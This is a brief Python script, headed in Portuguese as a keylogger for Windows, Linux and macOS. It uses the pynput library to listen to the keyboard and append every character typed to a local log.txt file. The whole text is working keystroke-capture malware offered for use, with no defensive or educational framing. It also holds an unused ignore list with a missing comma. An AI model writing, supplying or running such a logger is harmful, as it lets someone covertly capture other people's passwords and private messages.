          #Keylogger em Python, monitorador de teclas, captura de teclas, keylogger para Windows, Linux e MacOS#

from pynput import keyboard

IGNORAR = ["Key.shift", "Key.shift_r", "Key.ctrl", "Key.ctrl_r", "Key.alt", "Key.alt_r", "Key.cmd", "Key.cmd_r" "Key.tab", "Key.caps_lock", "Key.esc", "Key.up", "Key.down", "Key.left", "Key.right "]


def on_press(key):
       #se for uma tecla normal, letra ou número, adiciona ao log#
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        pass

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()